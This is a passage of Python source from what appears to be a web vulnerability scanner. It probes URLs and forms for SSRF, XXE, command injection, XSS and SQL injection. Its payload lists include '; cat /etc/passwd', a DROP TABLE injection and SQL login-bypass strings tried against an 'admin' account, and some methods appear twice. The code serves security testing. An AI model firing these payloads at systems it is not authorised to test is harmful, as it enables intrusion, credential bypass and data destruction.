                continue

        return vulnerabilities

    def _contains_sensitive_info(self, content: str, path: str) -> bool:
        """
        Check if content contains sensitive information.

        Args:
            content: File content
            path: File path

        Returns:
            True if sensitive information found
        """
        if not content:
            return False

        content_lower = content.lower()

        # Check for different types of sensitive information based on file type
        if path.endswith('.env'):
            return any(keyword in content_lower for keyword in [
                'password', 'secret', 'key', 'token', 'api_key'
            ])
        elif 'config' in path:
            return any(keyword in content_lower for keyword in [
                'password', 'database', 'mysql', 'postgresql', 'secret'
            ])
        elif 'phpinfo' in path or 'info.php' in path:
            return 'php version' in content_lower
        elif '.git' in path:
            return 'repositoryformatversion' in content_lower
        elif '.sql' in path:
            return any(keyword in content_lower for keyword in [
                'create table', 'insert into', 'database'
            ])

        return len(content) > 100  # Generic check for substantial content

    async def _test_ssrf(self, target: str) -> List[Dict[str, Any]]:
        """
        Test for Server-Side Request Forgery vulnerabilities.

        Args:
            target: Target URL

        Returns:
            List of SSRF vulnerabilities found
        """
        vulnerabilities = []

        # Parse URL to extract parameters
        parsed_url = urlparse(target)
        base_url = f"{parsed_url.scheme}://{parsed_url.netloc}{parsed_url.path}"
        params = parse_qs(parsed_url.query)

        if not params:
            # Test common SSRF parameter names
            test_params = ['url', 'uri', 'path', 'continue', 'dest', 'redirect', 'link']
            for param in test_params:
                test_url = f"{base_url}?{param}=http://example.com"
                vulns = await self._test_ssrf_on_parameter(test_url, param)
                vulnerabilities.extend(vulns)
        else:
            # Test existing parameters
            for param_name in params.keys():
                vulns = await self._test_ssrf_on_parameter(target, param_name)
                vulnerabilities.extend(vulns)

        return vulnerabilities

    async def _test_ssrf_on_parameter(self, url: str, param_name: str) -> List[Dict[str, Any]]:
        """
        Test SSRF on a specific parameter.

        Args:
            url: URL to test
            param_name: Parameter name to test

        Returns:
            List of SSRF vulnerabilities found
        """
        vulnerabilities = []

        # Test SSRF payloads
        for payload in self.SSRF_PAYLOADS[:8]:  # Limit for quick scan
            try:
                # Inject SSRF payload
                test_url = self._inject_payload_in_url(url, param_name, payload)

                # Make request
                response = await self._make_request(test_url)
                if not response:
                    continue

                content = response.get('content', '')
                status_code = response.get('status_code', 0)

                # Check for SSRF indicators
                if self._indicates_ssrf(content, payload, status_code):
                    vulnerabilities.append({
                        'type': 'Server-Side Request Forgery (SSRF)',
                        'severity': 'High',
                        'parameter': param_name,
                        'payload': payload,
                        'url': test_url,
                        'evidence': f"SSRF indicators found for payload: {payload}",
                        'method': 'Parameter injection',
                        'description': 'SSRF vulnerability detected'
                    })
                    break  # Found SSRF, no need to test more payloads

                await asyncio.sleep(0.1)

            except Exception as e:
                self.logger.debug(f"Error testing SSRF payload {payload}: {e}")
                continue

        return vulnerabilities

    def _indicates_ssrf(self, content: str, payload: str, status_code: int) -> bool:
        """
        Check if response indicates SSRF vulnerability.

        Args:
            content: Response content
            payload: SSRF payload used
            status_code: HTTP status code

        Returns:
            True if SSRF indicators found
        """
        # Check for internal network responses
        if 'localhost' in payload or '127.0.0.1' in payload:
            if status_code == 200 and len(content) > 100:
                return True

        # Check for cloud metadata responses
        if '169.254.169.254' in payload:
            if 'ami-id' in content.lower() or 'instance-id' in content.lower():
                return True

        # Check for file protocol responses
        if payload.startswith('file://'):
            if 'root:' in content or '/bin/bash' in content:
                return True

        return False

    async def _make_request(self, url: str) -> Optional[Dict[str, Any]]:
        """
        Make HTTP request and return response data.

        Args:
            url: URL to request

        Returns:
            Response data or None if failed
        """
        try:
            start_time = time.time()
            response = await self.http_client.async_get(url, timeout=self.timeout)
            response_time = time.time() - start_time

            if response:
                content = await response.text()
                response_data = {
                    'status_code': response.status,
                    'headers': dict(response.headers),
                    'content': content[:10000],  # Limit content size
                    'response_time': response_time,
                    'url': str(response.url)
                }

                return response_data

        except Exception as e:
            self.logger.debug(f"Request failed for {url}: {e}")

        return None

    async def _make_post_request(self, url: str, data: Dict[str, str]) -> Optional[Dict[str, Any]]:
        """
        Make HTTP POST request and return response data.

        Args:
            url: URL to request
            data: POST data

        Returns:
            Response data or None if failed
        """
        try:
            start_time = time.time()
            response = await self.http_client.async_post(url, data=data, timeout=self.timeout)
            response_time = time.time() - start_time

            if response:
                content = await response.text()
                response_data = {
                    'status_code': response.status,
                    'headers': dict(getattr(response, 'headers', {})),
                    'content': '',
                    'response_time': response_time,
                    'url': url
                }

                # Get content
                if hasattr(response, 'text'):
                    try:
                        content = await response.text() if asyncio.iscoroutine(response.text()) else response.text
                        response_data['content'] = content[:10000]  # Limit content size
                    except:
                        response_data['content'] = ''

                return response_data

        except Exception as e:
            self.logger.debug(f"POST request failed for {url}: {e}")

        return None

    def _generate_analysis(self, results: Dict[str, Any]) -> Dict[str, Any]:
        """
        Generate analysis from vulnerability scan results.

        Args:
            results: Vulnerability scan results

        Returns:
            Analysis summary
        """
        analysis = {
            'summary': {},
            'risk_assessment': {},
            'recommendations': [],
            'vulnerability_distribution': {}
        }

        # Count vulnerabilities by type and severity
        vuln_counts = {
            'total': 0,
            'critical': 0,
            'high': 0,
            'medium': 0,
            'low': 0
        }

        vuln_types = {}

        for category, vulns in results.items():
            if category == 'summary':
                continue

            for vuln in vulns:
                vuln_counts['total'] += 1

                severity = vuln.get('severity', 'Low').lower()
                if severity in vuln_counts:
                    vuln_counts[severity] += 1

                vuln_type = vuln.get('type', 'Unknown')
                vuln_types[vuln_type] = vuln_types.get(vuln_type, 0) + 1

        analysis['summary'] = vuln_counts
        analysis['vulnerability_distribution'] = vuln_types

        # Risk assessment
        risk_score = 0
        if vuln_counts['critical'] > 0:
            risk_score = 100
        elif vuln_counts['high'] > 0:
            risk_score = 80
        elif vuln_counts['medium'] > 0:
            risk_score = 60
        elif vuln_counts['total'] > 0:
            risk_score = 40
        else:
            risk_score = 20

        analysis['risk_assessment'] = {
            'risk_score': risk_score,
            'risk_level': self._get_risk_level(risk_score),
            'critical_issues': vuln_counts['critical'],
            'immediate_action_required': vuln_counts['critical'] > 0 or vuln_counts['high'] > 0
        }

        # Generate recommendations
        if vuln_counts['critical'] > 0:
            analysis['recommendations'].append("URGENT: Critical vulnerabilities found - immediate patching required")

        if vuln_counts['high'] > 0:
            analysis['recommendations'].append("High severity vulnerabilities detected - prioritize remediation")

        if 'SQL Injection' in vuln_types:
            analysis['recommendations'].append("Implement parameterized queries to prevent SQL injection")

        if 'Cross-Site Scripting (XSS)' in vuln_types:
            analysis['recommendations'].append("Implement proper input validation and output encoding")

        if 'Directory Traversal' in vuln_types:
            analysis['recommendations'].append("Validate and sanitize file path inputs")

        if 'Authentication Bypass' in vuln_types:
            analysis['recommendations'].append("Review and strengthen authentication mechanisms")

        if 'Information Disclosure' in vuln_types:
            analysis['recommendations'].append("Remove or secure sensitive files from public access")

        if vuln_counts['total'] == 0:
            analysis['recommendations'].append("No vulnerabilities detected in quick scan - consider comprehensive testing")

        return analysis

    def _get_risk_level(self, risk_score: int) -> str:
        """
        Get risk level based on risk score.

        Args:
            risk_score: Numeric risk score

        Returns:
            Risk level string
        """
        if risk_score >= 80:
            return "Critical"
        elif risk_score >= 60:
            return "High"
        elif risk_score >= 40:
            return "Medium"
        elif risk_score >= 20:
            return "Low"
        else:
            return "Minimal"

    async def _test_command_injection(self, target: str) -> List[Dict[str, Any]]:
        """
        Test for Command Injection vulnerabilities.

        Args:
            target: Target URL

        Returns:
            List of command injection vulnerabilities found
        """
        vulnerabilities = []

        # Parse URL to extract parameters
        parsed_url = urlparse(target)
        base_url = f"{parsed_url.scheme}://{parsed_url.netloc}{parsed_url.path}"
        params = parse_qs(parsed_url.query)

        if not params:
            # Test common command injection parameter names
            test_params = ['cmd', 'command', 'exec', 'system', 'ping', 'host']
            for param in test_params:
                test_url = f"{base_url}?{param}=test"
                vulns = await self._test_command_injection_on_parameter(test_url, param)
                vulnerabilities.extend(vulns)
        else:
            # Test existing parameters
            for param_name in params.keys():
                vulns = await self._test_command_injection_on_parameter(target, param_name)
                vulnerabilities.extend(vulns)

        return vulnerabilities

    async def _test_command_injection_on_parameter(self, url: str, param_name: str) -> List[Dict[str, Any]]:
        """
        Test command injection on a specific parameter.

        Args:
            url: URL to test
            param_name: Parameter name to test

        Returns:
            List of command injection vulnerabilities found
        """
        vulnerabilities = []

        # Get baseline response
        try:
            baseline_response = await self._make_request(url)
            if not baseline_response:
                return vulnerabilities

            baseline_time = baseline_response.get('response_time', 0)

        except Exception as e:
            self.logger.debug(f"Failed to get baseline for {url}: {e}")
            return vulnerabilities

        # Test command injection payloads
        for payload in self.COMMAND_INJECTION_PAYLOADS[:10]:  # Limit for quick scan
            try:
                # Inject command injection payload
                test_url = self._inject_payload_in_url(url, param_name, payload)

                # Make request
                response = await self._make_request(test_url)
                if not response:
                    continue

                content = response.get('content', '')
                response_time = response.get('response_time', 0)

                # Check for command injection indicators
                if self._indicates_command_injection(content, payload, response_time, baseline_time):
                    vulnerabilities.append({
                        'type': 'Command Injection',
                        'severity': 'Critical',
                        'parameter': param_name,
                        'payload': payload,
                        'url': test_url,
                        'evidence': f"Command injection indicators found for payload: {payload}",
                        'method': 'Parameter injection',
                        'description': 'Command injection vulnerability detected'
                    })
                    break  # Found vulnerability

                await asyncio.sleep(0.1)

            except Exception as e:
                self.logger.debug(f"Error testing command injection payload {payload}: {e}")
                continue

        return vulnerabilities

    def _indicates_command_injection(self, content: str, payload: str, response_time: float, baseline_time: float) -> bool:
        """
        Check if response indicates command injection vulnerability.

        Args:
            content: Response content
            payload: Command injection payload used
            response_time: Response time
            baseline_time: Baseline response time

        Returns:
            True if command injection indicators found
        """
        # Check for time-based command injection
        if 'sleep' in payload.lower() or 'ping' in payload.lower():
            if response_time > baseline_time + 4:  # 4+ second delay
                return True

        # Check for command output patterns
        command_outputs = [
            'uid=', 'gid=', 'groups=',  # id command
            'root:', '/bin/bash', '/bin/sh',  # passwd file
            'total ', 'drwx', '-rw-',  # ls command
            'volume serial number',  # dir command (Windows)
            'directory of'  # dir command (Windows)
        ]

        content_lower = content.lower()
        for output_pattern in command_outputs:
            if output_pattern in content_lower:
                return True

        return False

    async def _test_xxe(self, target: str) -> List[Dict[str, Any]]:
        """
        Test for XXE (XML External Entity) vulnerabilities.

        Args:
            target: Target URL

        Returns:
            List of XXE vulnerabilities found
        """
        vulnerabilities = []

        # Test XXE payloads
        for payload in self.XXE_PAYLOADS[:3]:  # Limit for quick scan
            try:
                # Make POST request with XML payload
                response = await self._make_post_request_xml(target, payload)
                if not response:
                    continue

                content = response.get('content', '')
                status_code = response.get('status_code', 0)

                # Check for XXE indicators
                if self._indicates_xxe(content, payload):
                    vulnerabilities.append({
                        'type': 'XML External Entity (XXE)',
                        'severity': 'High',
                        'parameter': 'xml_body',
                        'payload': payload[:100] + '...',  # Truncate for display
                        'url': target,
                        'evidence': f"XXE indicators found in response",
                        'method': 'XML injection',
                        'description': 'XXE vulnerability detected'
                    })
                    break  # Found XXE

                await asyncio.sleep(0.2)

            except Exception as e:
                self.logger.debug(f"Error testing XXE payload: {e}")
                continue

        return vulnerabilities

    def _indicates_xxe(self, content: str, payload: str) -> bool:
        """
        Check if response indicates XXE vulnerability.

        Args:
            content: Response content
            payload: XXE payload used

        Returns:
            True if XXE indicators found
        """
        # Check for file content disclosure
        if 'file:///etc/passwd' in payload:
            if 'root:' in content or '/bin/bash' in content:
                return True

        # Check for SSRF via XXE
        if 'http://127.0.0.1' in payload or 'http://localhost' in payload:
            if len(content) > 100:  # Substantial response
                return True

        # Check for error messages that indicate XXE processing
        xxe_errors = [
            'xml parsing error',
            'external entity',
            'dtd processing',
            'entity reference'
        ]

        content_lower = content.lower()
        for error in xxe_errors:
            if error in content_lower:
                return True

        return False

    async def _make_post_request_xml(self, url: str, xml_data: str) -> Optional[Dict[str, Any]]:
        """
        Make HTTP POST request with XML data.

        Args:
            url: URL to request
            xml_data: XML data to send

        Returns:
            Response data or None if failed
        """
        try:
            # Use synchronous HTTP client in async context
            loop = asyncio.get_event_loop()

            # Create a custom post method for XML
            def post_xml():
                import requests
                headers = {
                    'Content-Type': 'application/xml',
                    'User-Agent': 'YunseeScan/1.0'
                }
                response = requests.post(url, data=xml_data, headers=headers, timeout=self.timeout)
                return response

            response = await loop.run_in_executor(None, post_xml)

            if response:
                response_data = {
                    'status_code': response.status_code,
                    'headers': dict(response.headers),
                    'content': '',
                    'response_time': 0,  # Not tracking time for XML requests
                    'url': url
                }

                # Get content
                try:
                    response_data['content'] = response.text[:10000]  # Limit content size
                except:
                    response_data['content'] = ''

                return response_data

        except Exception as e:
            self.logger.debug(f"XML POST request failed for {url}: {e}")

        return None

    async def _test_ssrf(self, target: str) -> List[Dict[str, Any]]:
        """
        Test for Server-Side Request Forgery vulnerabilities.

        Args:
            target: Target URL

        Returns:
            List of SSRF vulnerabilities found
        """
        vulnerabilities = []

        # Parse URL to extract parameters
        parsed_url = urlparse(target)
        base_url = f"{parsed_url.scheme}://{parsed_url.netloc}{parsed_url.path}"
        params = parse_qs(parsed_url.query)

        if not params:
            # Test common SSRF parameter names
            test_params = ['url', 'uri', 'path', 'continue', 'dest', 'redirect', 'link']
            for param in test_params:
                test_url = f"{base_url}?{param}=http://example.com"
                vulns = await self._test_ssrf_on_parameter(test_url, param)
                vulnerabilities.extend(vulns)
        else:
            # Test existing parameters
            for param_name in params.keys():
                vulns = await self._test_ssrf_on_parameter(target, param_name)
                vulnerabilities.extend(vulns)

        return vulnerabilities

    async def _test_ssrf_on_parameter(self, url: str, param_name: str) -> List[Dict[str, Any]]:
        """
        Test SSRF on a specific parameter.

        Args:
            url: URL to test
            param_name: Parameter name to test

        Returns:
            List of SSRF vulnerabilities found
        """
        vulnerabilities = []

        # Test SSRF payloads
        for payload in self.SSRF_PAYLOADS[:8]:  # Limit for quick scan
            try:
                # Inject SSRF payload
                test_url = self._inject_payload_in_url(url, param_name, payload)

                # Make request
                response = await self._make_request(test_url)
                if not response:
                    continue

                content = response.get('content', '')
                status_code = response.get('status_code', 0)

                # Check for SSRF indicators
                if self._indicates_ssrf(content, payload, status_code):
                    vulnerabilities.append({
                        'type': 'Server-Side Request Forgery (SSRF)',
                        'severity': 'High',
                        'parameter': param_name,
                        'payload': payload,
                        'url': test_url,
                        'evidence': f"SSRF indicators found for payload: {payload}",
                        'method': 'Parameter injection',
                        'description': 'SSRF vulnerability detected'
                    })
                    break  # Found SSRF, no need to test more payloads

                await asyncio.sleep(0.1)

            except Exception as e:
                self.logger.debug(f"Error testing SSRF payload {payload}: {e}")
                continue

        return vulnerabilities

    def _indicates_ssrf(self, content: str, payload: str, status_code: int) -> bool:
        """
        Check if response indicates SSRF vulnerability.

        Args:
            content: Response content
            payload: SSRF payload used
            status_code: HTTP status code

        Returns:
            True if SSRF indicators found
        """
        # Check for internal network responses
        if 'localhost' in payload or '127.0.0.1' in payload:
            if status_code == 200 and len(content) > 100:
                return True

        # Check for cloud metadata responses
        if '169.254.169.254' in payload:
            if 'ami-id' in content.lower() or 'instance-id' in content.lower():
                return True

        # Check for file protocol responses
        if payload.startswith('file://'):
            if 'root:' in content or '/bin/bash' in content:
                return True

        return False

    async def _test_form_vulnerabilities(self, target: str) -> List[Dict[str, Any]]:
        """
        Test vulnerabilities specifically in detected forms.

        Args:
            target: Target URL

        Returns:
            List of form-based vulnerabilities found
        """
        vulnerabilities = []

        try:
            # First, get the page content to detect forms
            response = await self._make_request(target)
            if not response:
                return vulnerabilities

            content = response.get('content', '')

            # Detect forms using the same logic as fingerprint detector
            forms = self._detect_forms_simple(content)

            if not forms:
                self.logger.debug("No forms detected for form-based vulnerability testing")
                return vulnerabilities

            self.logger.info(f"Found {len(forms)} forms for vulnerability testing")

            # Test each form for vulnerabilities
            for i, form in enumerate(forms):
                form_vulns = await self._test_single_form(target, form, i)
                vulnerabilities.extend(form_vulns)

                # Add delay between form tests
                if self.delay_between_requests > 0:
                    await asyncio.sleep(self.delay_between_requests)

        except Exception as e:
            self.logger.debug(f"Error in form vulnerability testing: {e}")

        return vulnerabilities

    def _detect_forms_simple(self, content: str) -> List[Dict[str, Any]]:
        """
        Simple form detection for vulnerability testing.

        Args:
            content: HTML content

        Returns:
            List of detected forms
        """
        forms = []

        # Find all forms using regex
        form_pattern = r'<form[^>]*>(.*?)</form>'
        form_matches = re.finditer(form_pattern, content, re.IGNORECASE | re.DOTALL)

        for form_match in form_matches:
            form_html = form_match.group(0)
            form_content = form_match.group(1)

            # Extract form attributes
            action = self._extract_attribute(form_html, 'action') or ''
            method = (self._extract_attribute(form_html, 'method') or 'GET').upper()

            # Find input fields
            inputs = []
            input_pattern = r'<input[^>]*>'
            input_matches = re.finditer(input_pattern, form_content, re.IGNORECASE)

            for input_match in input_matches:
                input_html = input_match.group(0)
                input_type = (self._extract_attribute(input_html, 'type') or 'text').lower()
                input_name = self._extract_attribute(input_html, 'name')

                if input_name and input_type not in ['submit', 'button', 'reset', 'hidden']:
                    inputs.append({
                        'name': input_name,
                        'type': input_type,
                        'html': input_html
                    })

            # Find textarea fields
            textarea_pattern = r'<textarea[^>]*name=["\']([^"\']+)["\'][^>]*>'
            textarea_matches = re.finditer(textarea_pattern, form_content, re.IGNORECASE)

            for textarea_match in textarea_matches:
                textarea_name = textarea_match.group(1)
                inputs.append({
                    'name': textarea_name,
                    'type': 'textarea',
                    'html': textarea_match.group(0)
                })

            # Only include forms with testable inputs
            if inputs:
                forms.append({
                    'action': action,
                    'method': method,
                    'inputs': inputs,
                    'form_html': form_html[:300]  # Limit size
                })

        return forms

    def _extract_attribute(self, html: str, attribute: str) -> Optional[str]:
        """
        Extract attribute value from HTML.

        Args:
            html: HTML string
            attribute: Attribute name

        Returns:
            Attribute value or None
        """
        patterns = [
            rf'{attribute}=["\']([^"\']*)["\']',
            rf'{attribute}=([^\s>]+)'
        ]

        for pattern in patterns:
            match = re.search(pattern, html, re.IGNORECASE)
            if match:
                return match.group(1)

        return None

    async def _test_single_form(self, base_url: str, form: Dict[str, Any], form_index: int) -> List[Dict[str, Any]]:
        """
        Test a single form for vulnerabilities.

        Args:
            base_url: Base URL of the page
            form: Form information
            form_index: Index of the form

        Returns:
            List of vulnerabilities found in this form
        """
        vulnerabilities = []

        # Construct form action URL
        action = form.get('action', '')
        if action:
            if action.startswith('http'):
                form_url = action
            elif action.startswith('/'):
                parsed_base = urlparse(base_url)
                form_url = f"{parsed_base.scheme}://{parsed_base.netloc}{action}"
            else:
                form_url = urljoin(base_url, action)
        else:
            form_url = base_url

        method = form.get('method', 'GET')
        inputs = form.get('inputs', [])

        # Test different vulnerability types on this form
        form_vulns = []

        # Test SQL injection on form inputs
        sql_vulns = await self._test_form_sql_injection(form_url, method, inputs, form_index)
        form_vulns.extend(sql_vulns)

        # Test XSS on form inputs
        xss_vulns = await self._test_form_xss(form_url, method, inputs, form_index)
        form_vulns.extend(xss_vulns)

        # Test command injection on form inputs
        cmd_vulns = await self._test_form_command_injection(form_url, method, inputs, form_index)
        form_vulns.extend(cmd_vulns)

        return form_vulns

    async def _test_form_sql_injection(self, form_url: str, method: str, inputs: List[Dict], form_index: int) -> List[Dict[str, Any]]:
        """
        Test SQL injection on form inputs, with special handling for login forms.

        Args:
            form_url: Form action URL
            method: HTTP method
            inputs: Form input fields
            form_index: Form index

        Returns:
            List of SQL injection vulnerabilities
        """
        vulnerabilities = []

        # Check if this is a login form
        is_login_form = self._is_login_form(inputs)

        if is_login_form:
            # Test login bypass with SQL injection
            login_vulns = await self._test_login_sql_bypass(form_url, method, inputs, form_index)
            vulnerabilities.extend(login_vulns)

        # Test general SQL injection payloads on each input
        test_payloads = ["'", "' OR '1'='1", "'; DROP TABLE users--", "' UNION SELECT NULL--"]

        for input_field in inputs:
            input_name = input_field.get('name')
            input_type = input_field.get('type', 'text')

            if not input_name or input_type in ['hidden', 'submit', 'button']:
                continue

            for payload in test_payloads:
                try:
                    # Prepare form data
                    form_data = {}
                    for inp in inputs:
                        if inp.get('name'):
                            if inp['name'] == input_name:
                                form_data[inp['name']] = payload
                            else:
                                form_data[inp['name']] = 'test'  # Default value

                    # Make request
                    if method.upper() == 'POST':
                        response = await self._make_post_request(form_url, form_data)
                    else:
                        # For GET, append as query parameters
                        query_string = urllib.parse.urlencode(form_data)
                        test_url = f"{form_url}?{query_string}"
                        response = await self._make_request(test_url)

                    if response:
                        content = response.get('content', '')

                        # Check for SQL error patterns
                        for pattern in self.ERROR_PATTERNS['sql_injection']:
                            if re.search(pattern, content, re.IGNORECASE):
                                vulnerabilities.append({
                                    'type': 'SQL Injection (Form-based)',
                                    'severity': 'High',
                                    'parameter': input_name,
                                    'payload': payload,
                                    'url': form_url,
                                    'method': method,
                                    'form_index': form_index,
                                    'evidence': f"SQL error pattern found: {pattern}",
                                    'description': f'SQL injection vulnerability in form field "{input_name}"'
                                })
                                return vulnerabilities  # Found one, stop testing this input

                    await asyncio.sleep(0.1)

                except Exception as e:
                    self.logger.debug(f"Error testing SQL injection on form: {e}")
                    continue

        return vulnerabilities

    def _is_login_form(self, inputs: List[Dict]) -> bool:
        """
        Check if the form is a login form.

        Args:
            inputs: Form input fields

        Returns:
            True if this appears to be a login form
        """
        has_password = False
        has_username = False

        for input_field in inputs:
            input_type = input_field.get('type', 'text').lower()
            input_name = (input_field.get('name') or '').lower()
            input_id = (input_field.get('id') or '').lower()

            # Check for password field
            if input_type == 'password':
                has_password = True

            # Check for username/email field
            if (input_type in ['text', 'email'] and
                any(keyword in input_name or keyword in input_id
                    for keyword in ['user', 'login', 'email', 'account', 'name'])):
                has_username = True

        return has_password and has_username

    async def _test_login_sql_bypass(self, form_url: str, method: str, inputs: List[Dict], form_index: int) -> List[Dict[str, Any]]:
        """
        Test SQL injection login bypass using universal passwords.

        Args:
            form_url: Form action URL
            method: HTTP method
            inputs: Form input fields
            form_index: Form index

        Returns:
            List of login bypass vulnerabilities
        """
        vulnerabilities = []

        # Find username and password fields
        username_field = None
        password_field = None

        for input_field in inputs:
            input_type = input_field.get('type', 'text').lower()
            input_name = (input_field.get('name') or '').lower()
            input_id = (input_field.get('id') or '').lower()

            if input_type == 'password':
                password_field = input_field.get('name')
            elif (input_type in ['text', 'email'] and
                  any(keyword in input_name or keyword in input_id
                      for keyword in ['user', 'login', 'email', 'account', 'name'])):
                username_field = input_field.get('name')

        if not username_field or not password_field:
            return vulnerabilities

        # SQL injection universal passwords for login bypass
        universal_passwords = [
            # Classic SQL injection bypasses
            "' OR '1'='1",
            "' OR 1=1--",
            "' OR 1=1#",
            "' OR 1=1/*",
            "admin' --",
            "admin' #",
            "admin'/*",
            "' OR 'x'='x",
            "' OR 'a'='a",
            "') OR ('1'='1",
            "') OR (1=1)--",

            # Union-based bypasses
            "' UNION SELECT 1,1,1--",
            "' UNION SELECT NULL,NULL,NULL--",
            "admin' UNION SELECT 1,1,1,1--",

            # Boolean-based bypasses
            "' OR 1=1 LIMIT 1--",
            "' OR 'admin'='admin",
            "' OR username='admin'--",

            # Time-based bypasses
            "' OR SLEEP(5)--",
            "' OR pg_sleep(5)--",

            # NoSQL injection bypasses
            "' || '1'=='1",
            "' || true || '",

            # Advanced bypasses
            "' OR EXISTS(SELECT * FROM users)--",
            "' OR (SELECT COUNT(*) FROM users)>0--",
            "' OR 1=1 AND '1'='1",
            "' OR 1=1 AND 'a'='a"
        ]

        # Test each universal password
        for password_payload in universal_passwords[:10]:  # Limit to top 10 for quick scan
            try:
                # Prepare form data with universal password
                form_data = {}
                for inp in inputs:
                    input_name = inp.get('name')
                    if not input_name:
                        continue

                    if input_name == username_field:
                        form_data[input_name] = 'admin'  # Common admin username
                    elif input_name == password_field:
                        form_data[input_name] = password_payload
                    else:
                        form_data[input_name] = 'test'  # Default value

                # Get baseline response first
                baseline_data = form_data.copy()
                baseline_data[password_field] = 'wrongpassword123'

                if method.upper() == 'POST':
                    baseline_response = await self._make_post_request(form_url, baseline_data)
                    test_response = await self._make_post_request(form_url, form_data)
                else:
                    baseline_query = urllib.parse.urlencode(baseline_data)
                    test_query = urllib.parse.urlencode(form_data)
                    baseline_url = f"{form_url}?{baseline_query}"
                    test_url = f"{form_url}?{test_query}"
                    baseline_response = await self._make_request(baseline_url)
                    test_response = await self._make_request(test_url)

                if baseline_response and test_response:
                    baseline_content = baseline_response.get('content', '')
                    test_content = test_response.get('content', '')

                    # Check for successful login bypass indicators
                    if self._indicates_login_bypass(baseline_content, test_content, password_payload):
                        vulnerabilities.append({
                            'type': 'SQL Injection Login Bypass',
                            'severity': 'Critical',
                            'parameter': f"{username_field}, {password_field}",
                            'payload': f"admin / {password_payload}",
                            'url': form_url,
                            'method': method,
                            'form_index': form_index,
                            'evidence': f"Login bypass successful with universal password: {password_payload}",
                            'description': f'SQL injection login bypass vulnerability - authentication can be bypassed'
                        })
                        break  # Found bypass, no need to test more

                await asyncio.sleep(0.2)  # Longer delay for login attempts

            except Exception as e:
                self.logger.debug(f"Error testing login bypass: {e}")
                continue

        return vulnerabilities

    def _indicates_login_bypass(self, baseline_content: str, test_content: str, payload: str) -> bool:
        """
        Check if the response indicates successful login bypass.

        Args:
            baseline_content: Response content with wrong password
            test_content: Response content with SQL injection payload
            payload: SQL injection payload used

        Returns:
            True if login bypass is indicated
        """
        # Check for different response content (successful login vs failed login)
        if len(test_content) != len(baseline_content):
            # Check for successful login indicators
            success_indicators = [
                'welcome', 'dashboard', 'logout', 'profile', 'admin panel',
                'control panel', 'user panel', 'home page', 'main page',
                'successfully logged in', 'login successful', 'authentication successful'
            ]

            test_lower = test_content.lower()
            for indicator in success_indicators:
                if indicator in test_lower and indicator not in baseline_content.lower():
                    return True

            # Check for redirect indicators (successful login often redirects)
            if ('location.href' in test_content.lower() or
                'window.location' in test_content.lower() or
                'redirect' in test_content.lower()):
                return True

        # Check for SQL error patterns that might indicate successful injection
        sql_success_patterns = [
            r'mysql_num_rows.*?0',
            r'mysql_fetch_array.*?false',
            r'query.*?returned.*?0.*?rows',
            r'no.*?rows.*?returned'
        ]

        for pattern in sql_success_patterns:
            if re.search(pattern, test_content, re.IGNORECASE):
                return True

        return False

    async def _test_form_xss(self, form_url: str, method: str, inputs: List[Dict], form_index: int) -> List[Dict[str, Any]]:
        """
        Test XSS on form inputs.

        Args:
            form_url: Form action URL
            method: HTTP method
            inputs: Form input fields
            form_index: Form index

        Returns:
            List of XSS vulnerabilities
        """
        vulnerabilities = []

        # Test a few key XSS payloads
        test_payloads = [
            "<script>alert('XSS')</script>",
            "<img src=x onerror=alert('XSS')>",
            "';alert('XSS');//",
            "<svg onload=alert('XSS')>"
        ]

        for input_field in inputs:
            input_name = input_field.get('name')
            input_type = input_field.get('type', 'text')

            if not input_name or input_type in ['password', 'hidden']:
                continue

            for payload in test_payloads:
                try:
                    # Prepare form data
                    form_data = {}
                    for inp in inputs:
                        if inp.get('name'):
                            if inp['name'] == input_name:
                                form_data[inp['name']] = payload
                            else:
                                form_data[inp['name']] = 'test'  # Default value

                    # Make request
                    if method.upper() == 'POST':
                        response = await self._make_post_request(form_url, form_data)
                    else:
                        query_string = urllib.parse.urlencode(form_data)
                        test_url = f"{form_url}?{query_string}"
                        response = await self._make_request(test_url)

                    if response:
                        content = response.get('content', '')

                        # Check if payload is reflected
                        if payload in content:
                            # Check if it's in a dangerous context
                            if self._is_dangerous_xss_context(content, payload):
                                vulnerabilities.append({
                                    'type': 'Cross-Site Scripting (Form-based)',
                                    'severity': 'Medium',
                                    'parameter': input_name,
                                    'payload': payload,
                                    'url': form_url,
                                    'method': method,
                                    'form_index': form_index,
                                    'evidence': f"XSS payload reflected: {payload[:50]}...",
                                    'description': f'XSS vulnerability in form field "{input_name}"'
                                })
                                return vulnerabilities  # Found one, stop testing this input

                    await asyncio.sleep(0.1)

                except Exception as e:
                    self.logger.debug(f"Error testing XSS on form: {e}")
                    continue

        return vulnerabilities

    async def _test_form_command_injection(self, form_url: str, method: str, inputs: List[Dict], form_index: int) -> List[Dict[str, Any]]:
        """
        Test command injection on form inputs.

        Args:
            form_url: Form action URL
            method: HTTP method
            inputs: Form input fields
            form_index: Form index

        Returns:
            List of command injection vulnerabilities
        """
        vulnerabilities = []

        # Test a few key command injection payloads
        test_payloads = ["; ls", "| whoami", "&& id", "; cat /etc/passwd"]

        for input_field in inputs:
            input_name = input_field.get('name')
            input_type = input_field.get('type', 'text')

            if not input_name or input_type in ['password', 'hidden']:
                continue

            # Get baseline response first
            try:
                baseline_data = {}
                for inp in inputs:
                    if inp.get('name'):
                        baseline_data[inp['name']] = 'test'

                if method.upper() == 'POST':
                    baseline_response = await self._make_post_request(form_url, baseline_data)
                else:
                    query_string = urllib.parse.urlencode(baseline_data)
                    test_url = f"{form_url}?{query_string}"
                    baseline_response = await self._make_request(test_url)

                if not baseline_response:
                    continue

                baseline_time = baseline_response.get('response_time', 0)

            except Exception as e:
                self.logger.debug(f"Failed to get baseline for form command injection: {e}")
                continue

            for payload in test_payloads:
                try:
                    # Prepare form data
                    form_data = {}
                    for inp in inputs:
                        if inp.get('name'):
                            if inp['name'] == input_name:
                                form_data[inp['name']] = f"test{payload}"
                            else:
                                form_data[inp['name']] = 'test'

                    # Make request
                    if method.upper() == 'POST':
                        response = await self._make_post_request(form_url, form_data)
                    else:
                        query_string = urllib.parse.urlencode(form_data)
                        test_url = f"{form_url}?{query_string}"
                        response = await self._make_request(test_url)

                    if response:
                        content = response.get('content', '')
                        response_time = response.get('response_time', 0)

                        # Check for command injection indicators
                        if self._indicates_command_injection(content, payload, response_time, baseline_time):
                            vulnerabilities.append({
                                'type': 'Command Injection (Form-based)',
                                'severity': 'Critical',
                                'parameter': input_name,
                                'payload': payload,
                                'url': form_url,
                                'method': method,
                                'form_index': form_index,
                                'evidence': f"Command injection indicators found",
                                'description': f'Command injection vulnerability in form field "{input_name}"'
                            })
